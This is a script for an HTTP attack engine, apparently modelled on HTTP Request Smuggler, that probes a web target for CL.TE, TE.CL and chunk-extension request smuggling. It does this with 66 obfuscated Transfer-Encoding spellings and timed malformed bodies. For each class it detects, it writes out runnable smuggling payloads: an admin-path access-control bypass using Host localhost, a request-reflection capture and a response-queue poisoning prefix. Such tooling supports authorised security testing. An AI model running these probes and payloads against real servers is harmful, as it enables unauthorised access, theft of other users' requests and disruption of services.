// CL.TE / TE.CL and chunk-extension TERM.EXT detection by timeout (HTTP Request Smuggler): target.req is a POST without body, Content-Length or Transfer-Encoding, with %s alone on a header line; 66 Transfer-Encoding spellings go there, plus a bare-LF chunk-extension probe. Keeps the control and probe rows for every class found (not only the first) and prints one JSON verdict line (open with runnable next_calls and uses for every class, not_shown otherwise). base_input = timeout seconds (default 10).
fn queue_requests(target, wordlists) {
    let secs = if target.base_input == "" { 10 } else { parse_int(target.base_input) };
    let engine = request_engine(#{ endpoint: target.endpoint, concurrent_connections: 5, requests_per_connection: 1, timeout: secs, max_retries_per_request: 0, max_queue_size: 0 });
    engine.set_state("got_clte", false);
    engine.set_state("got_tecl", false);
    engine.set_state("got_chunkext", false);
    engine.set_state("sent", 0);
    engine.set_state("spell_clte", "");
    engine.set_state("spell_tecl", "");
    for te in spellings() { probe(engine, te, "synced"); }
    probe_chunk(engine, "chunk control");
    engine.complete();
    finish(engine, secs);
}
// HTTP Request Smuggler's permutations that fit on the Transfer-Encoding line.
fn spellings() {
    let list = [
        "Transfer-Encoding: chunked",
        "Transfer Encoding: chunked",
        "Transfer-Encoding : chunked",
        "Foo: bar\r\n Transfer-Encoding: chunked",
        "Foo: bar\r\n\tTransfer-Encoding: chunked",
        "Transfer-Encoding:  chunked",
        "Transfer-Encoding:chunked",
        "Transfer-Encoding:\n chunked",
        "Transfer-Encoding:\r\n \r\n chunked",
        "Transfer-Encoding\n : chunked",
        "Foo: bar\rTransfer-Encoding: chunked",
        "Foo: bar\nTransfer-Encoding: chunked",
        "Transfer-Encoding: \n\x0bchunked",
        "Transfer-Encoding: \r\n\tchunked",
        "tRANSFER-ENCODING: chunked",
        "TRANSFER-ENCODING: chunked",
        "Foo: bar\r\n\rTransfer-Encoding: chunked",
        "Tra\rnsfer-Encoding: chunked",
        "Connection: Transfer-Encoding\r\nTransfer-Encoding: chunked",
        "Transfer-Encoding x: chunked",
        "Transfer\\Encoding: chunked",
        "Transfer-Encoding\x85: chunked",
        "Transfer-Encoding\xa0: chunked",
        "Transfer-Encoding\xad: chunked",
        "Transfer\xadEncoding: chunked",
        "Transfer-Encoding:\xffchunked",
        "Transfer-Encoding:\xa0chunked",
        "Transfer-Encoding: chunked, identity",
        "Transfer-Encoding: identity, chunked",
        "Content-Encoding: chunked",
        "Transfer-Encoding: \"chunked\"",
        "Transfer-Encoding: 'chunked'",
        "Transfer-Encoding: chunked\r\nTransfer-encoding: identity",
        "Transfer-Encoding: chunk",
        "Transfer-Encoding: identity\r\nTransfer-Encoding: chunked",
        "Transfer-Encoding: identity, chunked, identity",
        "Transfer-%45ncoding: chunked",
        "Transf\x82r-Encoding: chunked",
        "Transfer-Encoding: ch\x96nked",
        "Transfer-Encoding: =?iso-8859-1?B?Y2h1bmtlZA==?=",
        "Transfer-Encoding: =?UTF-8?B?Y2h1bmtlZA==?=",
        "Range: bytes=0-0\r\nTransfer-Encoding: chunked",
    ];
    for c in ["\x00", "\t", "\x0b", "\x0c", "\r", "\x7f"] {
        list.push("Transfer-Encoding:" + c + "chunked");
        list.push("Transfer-Encoding: " + c + "chunked");
        list.push("Transfer-Encoding: chunked" + c);
        list.push("Transfer-Encoding" + c + ": chunked");
    }
    list
}
// Queues one probe: the chunked body and the Content-Length its step declares.
fn probe(engine, te, step) {
    let ok = "3\r\nx=y\r\n0\r\n\r\n";
    let bad = "3\r\nx=y\r\n1\r\nZ\r\nQ\r\n\r\n";
    let body = ok;
    let length = ok.len();
    if step == "break" || step == "break again" { body = bad; length = bad.len(); }
    // Cut inside the 1-byte chunk: a back-end reading chunks waits for the rest.
    if step == "CL.TE" || step == "CL.TE again" { body = bad; length = bad.len() - 6; }
    // One byte past the last chunk: a back-end reading Content-Length waits for it.
    if step == "TE.CL" || step == "TE.CL again" { body = ok + "X"; length = ok.len() + 1; }
    let head = target.req.sub_string(0, target.req.index_of("\r\n\r\n"));
    engine.queue(head + "\r\nContent-Length: " + length + "\r\nConnection: close\r\n\r\n" + body, te, #{ label: step, fix_content_length: false });
}
// A chunk-size line ending in bare LF inside a chunk extension (TERM.EXT, w4ke.info;
// Jetty GHSA-xc35-c22g-239h, Netty GHSA-fghv-69vj-qj49): the front-end terminates the
// chunk-size line at LF and waits for a long chunk; a strict back-end reads it whole.
fn probe_chunk(engine, step) {
    let ok = "3\r\nx=y\r\n0\r\n\r\n";
    let lf = "2; \nxx\r\n45\r\n0\r\n\r\n";
    let body = if step == "chunk control" || step == "chunk control again" { ok } else { lf };
    let head = target.req.sub_string(0, target.req.index_of("\r\n\r\n"));
    engine.queue(head + "\r\nConnection: close\r\n\r\n" + body, "Transfer-Encoding: chunked", #{ label: step, fix_content_length: false });
}
fn answered(r) { r.status != 0 && r.status != 429 && r.status != 503 }
fn handle_response(req, interesting) {
    let engine = req.engine;
    engine.set_state("sent", engine.state("sent") + 1);
    let te = if req.words.len() > 0 { req.words[0] } else { "" };
    let step = req.label;
    let timed_out = req.error == "timed out reading the response";
    if step == "chunk control" {
        if answered(req) {
            engine.set_state("chunk_control", req);
            probe_chunk(engine, "chunk");
        }
        return;
    }
    if step == "chunk" {
        if timed_out { probe_chunk(engine, "chunk control again"); }
        return;
    }
    if step == "chunk control again" {
        if answered(req) {
            engine.set_state("chunk_control", req);
            probe_chunk(engine, "chunk again");
        }
        return;
    }
    if step == "chunk again" {
        if timed_out && !engine.state("got_chunkext") {
            let control = engine.state("chunk_control");
            if control == () { return; }
            control.label = "TERM.EXT control";
            req.label = "TERM.EXT";
            table.add(control);
            table.add(req);
            engine.set_state("got_chunkext", true);
        }
        return;
    }
    if step == "synced" {
        if answered(req) { probe(engine, te, "break"); }
    } else if step == "break" {
        if timed_out {
            if engine.state("got_tecl") { return; }
            probe(engine, te, "TE.CL");
        } else {
            probe(engine, te, "CL.TE");
        }
    } else if step == "CL.TE" {
        // The TE.CL probe poisons a CL.TE back-end, so it only follows a CL.TE probe that was answered.
        if timed_out {
            if engine.state("got_clte") { return; }
            probe(engine, te, "break again");
        } else {
            if engine.state("got_tecl") { return; }
            probe(engine, te, "TE.CL");
        }
    } else if step == "TE.CL" {
        if timed_out {
            if engine.state("got_tecl") { return; }
            probe(engine, te, "synced again");
        }
    } else if step == "break again" || step == "synced again" {
        if !answered(req) { return; }
        engine.set_state("ctl:" + te, req);
        probe(engine, te, if step == "break again" { "CL.TE again" } else { "TE.CL again" });
    } else if timed_out {
        let kind = step.sub_string(0, 5);
        if kind == "CL.TE" && engine.state("got_clte") { return; }
        if kind == "TE.CL" && engine.state("got_tecl") { return; }
        let control = engine.state("ctl:" + te);
        if control == () { return; }
        control.label = kind + " control";
        req.label = kind;
        table.add(control);
        table.add(req);
        if kind == "CL.TE" {
            engine.set_state("got_clte", true);
            engine.set_state("spell_clte", te);
        } else {
            engine.set_state("got_tecl", true);
            engine.set_state("spell_tecl", te);
        }
    }
}
fn host() {
    let h = if target.endpoint.contains("://") { target.endpoint.split("://")[1] } else { "localhost" };
    let cut = -1;
    for ch in ["/", "?", "#"] {
        let i = h.index_of(ch);
        if i >= 0 && (cut < 0 || i < cut) { cut = i; }
    }
    if cut >= 0 { h = h.sub_string(0, cut); }
    h
}
fn request_for(method, path, h, cl) {
    method + " " + path + " HTTP/1.1\r\nHost: " + h + "\r\nContent-Type: application/x-www-form-urlencoded\r\nContent-Length: " + cl + "\r\n\r\nx=1"
}
fn strip_content_length(head) {
    let out = "";
    let first = true;
    for line in head.split("\r\n") {
        if first { out = line; first = false; continue; }
        let lower = line.to_lower();
        if lower.contains(":") && lower.sub_string(0, lower.index_of(":")).trim() == "content-length" { continue; }
        out += "\r\n" + line;
    }
    out
}
fn confirm_request(cls, spell) {
    let req = target.req;
    req.replace("%s", spell);
    let sep = req.index_of("\r\n\r\n");
    let head = if sep >= 0 { req.sub_string(0, sep) } else { req };
    let body = if sep >= 0 { req.sub_string(sep + 4) } else { "" };
    if body == "" { body = "0\r\n\r\n"; }
    head = strip_content_length(head);
    if cls != "TERM.EXT" { head += "\r\nContent-Length: " + body.len(); }
    head + "\r\n\r\n" + body
}
fn default_prefix(cls) {
    let h = host();
    if cls == "CL.TE" {
        "GET /fjn404" + randstr(8, true) + " HTTP/1.1\r\nX-Ignore: X"
    } else if cls == "TE.CL" {
        request_for("GET", "/fjn404" + randstr(8, true), h, "15")
    } else {
        "GET /fjn404" + randstr(8, true) + " HTTP/1.1\r\nHost: " + h + "\r\nX-Ignore: X"
    }
}
fn use_prefix(cls, kind, req_len) {
    let h = host();
    if kind == "bypass" {
        if cls == "TE.CL" {
            request_for("GET", "/admin", "localhost", "15")
        } else if cls == "TERM.EXT" {
            "GET /admin HTTP/1.1\r\nHost: localhost\r\nX-Ignore: X"
        } else {
            "GET /admin HTTP/1.1\r\nHost: localhost\r\nX-Ignore: X"
        }
    } else if kind == "reflect" {
        if cls == "TE.CL" {
            request_for("POST", "/reflect", h, "" + req_len)
        } else {
            "POST /reflect HTTP/1.1\r\nHost: " + h + "\r\nContent-Length: " + req_len + "\r\n\r\n"
        }
    } else {
        let p = "/fjn404q" + randstr(8, true);
        if cls == "TE.CL" {
            request_for("GET", p, h, "15")
        } else if cls == "TERM.EXT" {
            "GET " + p + " HTTP/1.1\r\nHost: " + h + "\r\nX-Ignore: X"
        } else {
            "GET " + p + " HTTP/1.1\r\nHost: " + h + "\r\nX-Ignore: X"
        }
    }
}
fn example_for(cls) {
    if cls == "CL.TE" { "smuggle-cl-te" }
    else if cls == "TE.CL" { "smuggle-te-cl" }
    else { "smuggle-chunk-ext" }
}
fn next_call(example, request, prefix) {
    let o = #{ example: example, request: request, base_input: prefix };
    if target.endpoint != "" { o.endpoint = target.endpoint; }
    o
}
fn finish(engine, secs) {
    let found = [];
    let calls = [];
    let uses = [];
    let untested = [
        "CL.0: smuggle-cl0",
        "H2.CL: smuggle-h2-cl",
        "H2.TE: smuggle-h2-te",
        "H2 tunnel: smuggle-h2-tunnel",
        "pause-based: smuggle-pause",
        "TERM.TRAIL / TRAIL.TERM forms: chunk extension probe covers only bare LF"
    ];
    let items = [];
    if engine.state("got_clte") {
        items.push(#{ cls: "CL.TE", spell: engine.state("spell_clte"), display: engine.state("spell_clte") });
    }
    if engine.state("got_tecl") {
        items.push(#{ cls: "TE.CL", spell: engine.state("spell_tecl"), display: engine.state("spell_tecl") });
    }
    if engine.state("got_chunkext") {
        items.push(#{ cls: "TERM.EXT", spell: "Transfer-Encoding: chunked", display: "Transfer-Encoding: chunked (LF in chunk extension)" });
    }
    for it in items {
        let cls = it.cls;
        let req = confirm_request(cls, it.spell);
        let ex = example_for(cls);
        found.push(#{ class: cls, spelling: it.display });
        calls.push(next_call(ex, req, default_prefix(cls)));
        uses.push(#{ class: cls, name: "bypass", intruder: next_call(ex, req, use_prefix(cls, "bypass", req.len())) });
        uses.push(#{ class: cls, name: "reflect", intruder: next_call(ex, req, use_prefix(cls, "reflect", req.len())) });
        uses.push(#{ class: cls, name: "queue", intruder: next_call(ex, req, use_prefix(cls, "queue", req.len())) });
    }
    let verdict = if found.len() > 0 { "open" } else { "not_shown" };
    let reason = if found.len() > 0 {
        "framing timeout lead (not proof yet): confirm every found class with next_calls; timeout alone is never a finding"
    } else {
        "no framing timeout across the 66 Transfer-Encoding spellings and the chunk-extension probe; untested classes: CL.0 (smuggle-cl0), H2.CL (smuggle-h2-cl), H2.TE (smuggle-h2-te), H2.TUNNEL (smuggle-h2-tunnel), pause-based (smuggle-pause)"
    };
    print(json_encode(#{
        verdict: verdict, found: found, reason: reason, sent: engine.state("sent"),
        untested: untested,
        unsent: untested,
        next: if calls.len() > 0 { calls[0] } else { () },
        next_calls: calls, uses: uses
    }));
}
